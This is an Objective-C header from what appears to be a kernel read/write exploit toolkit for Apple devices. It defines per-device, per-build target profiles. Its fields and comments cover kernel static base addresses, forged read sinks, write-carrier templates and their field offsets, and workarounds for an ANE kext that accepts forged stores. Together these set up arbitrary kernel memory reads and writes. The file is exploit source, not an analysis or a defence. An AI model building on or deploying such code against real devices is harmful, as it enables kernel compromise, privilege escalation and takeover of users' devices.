#import <Foundation/Foundation.h>

NS_ASSUME_NONNULL_BEGIN

typedef struct {
    const char *identifier;
    const char *machine;
    const char *build;
    // Runtime-sealed public API surface for this exact profile.
    uint64_t capabilities;

    // The disclosure validates its exact kernelcache against the running
    // build, then this profile independently seals the expected static base.
    uint64_t staticKernelBase;
    uint64_t imageSize;
    uint64_t traceRingBase;
    uint64_t traceRingCounter;
    uint64_t scratchBase;
    uint64_t scratchSize;
    uint64_t textExecBase;
    uint64_t textExecProbeSize;
    uint64_t hostVMInfo64ControlBase;
    uint64_t hostVMInfo64DataBase;
    size_t hostVMInfo64Size;
    // Exact-build host_statistics64 cache record used for bounded bulk
    // copyout. Zero disables the cache-pointer backend for that profile.
    uint64_t bulkReadControlBase;
    uint64_t bulkReadDataBase;
    uint32_t bulkReadFlavor;
    uint32_t bulkReadCount;
    // A second frozen cache observes bulkReadControlBase+0x18 as data. This
    // acknowledges each primary-pointer store before it can be dereferenced.
    uint64_t bulkReadAckControlBase;
    uint64_t bulkReadAckDataBase;
    uint32_t bulkReadAckFlavor;
    uint32_t bulkReadAckCount;
    // Optional base of the post-parser {auxiliary, read-envelope} pointer
    // pair.  Zero means the target's caller uses the legacy pair below.
    uint32_t readPostObjectLinkOffset;
    uint32_t readSinkLowPlane;
    uint32_t readSinkHighPlane;
    /* Nonzero on a build whose NATIVE zero carrier loads and stores nothing, as
     * ANE 10.19.6 does: the bias, in bytes, from the read carrier's forged sink
     * to the qword its own `str xzr,[sink,#0xa0]` clears.  Set it to 0xa0 and a
     * requested zero is issued by biasing that proven sink down instead of by
     * the native zero graph.  Zero means the native carrier is used. */
    uint32_t zeroViaReadSinkBias;

    /* Nonzero where this row's kext ACCEPTS the write carrier after the store
     * instead of refusing it, and the store still lands.  The carriers were
     * built against kexts that answer with a pinned post-store refusal, so a
     * clean load is otherwise treated as "did not reach the pinned post-store
     * failure" (code 22) on any row whose carriers are validated.  That
     * disposition is not wrong everywhere: on ANE 10.19.6 every max load comes
     * back accepted-unpinned and the full proof passes anyway.  Setting this
     * records that measured answer so a validated row does not refuse its own
     * writes.  Zero keeps the pinned-refusal expectation. */
    uint32_t cleanLoadIsPinnedOutcome;
    uint32_t hwxCPUSubtype;

    const char *readTemplate;
    size_t readTemplateSize;
    const char *readTemplateSHA256;
    const char *writeTemplate;
    size_t writeTemplateSize;
    const char *writeTemplateSHA256;
    uint32_t writeLowPlane;
    uint32_t writeHighPlane;
    // Byte offsets of the write carrier's mutable fields, for rows whose
    // carrier is not the stock three-procedure write_max_template.  Zero means
    // "use the write_max_template offsets", so every row built against that
    // carrier needs none of these set.  A single-procedure carrier keeps the
    // same field layout inside its one procedure, so only the base changes.
    uint32_t writeLowPlaneOffset;
    uint32_t writeAddressLowOffset;
    uint32_t writeHighPlaneOffset;
    uint32_t writeAddressHighOffset;
    uint32_t writeGuardOffset;
    uint32_t writeClearOffset;
    uint32_t writeValueLowOffset;
    uint32_t exactBindVectorOffset;
    const char *exactWriteTemplate;
    size_t exactWriteTemplateSize;
    const char *exactWriteTemplateSHA256;
    const char *zeroTemplate;
    size_t zeroTemplateSize;
    const char *zeroTemplateSHA256;
    uint32_t zeroMapCount;
} KRWTargetProfile;

FOUNDATION_EXPORT const KRWTargetProfile *_Nullable
KRWTargetProfileFind(NSString *machine, NSString *build);

FOUNDATION_EXPORT NSString *KRWTargetProfileName(const KRWTargetProfile *profile);

NS_ASSUME_NONNULL_END
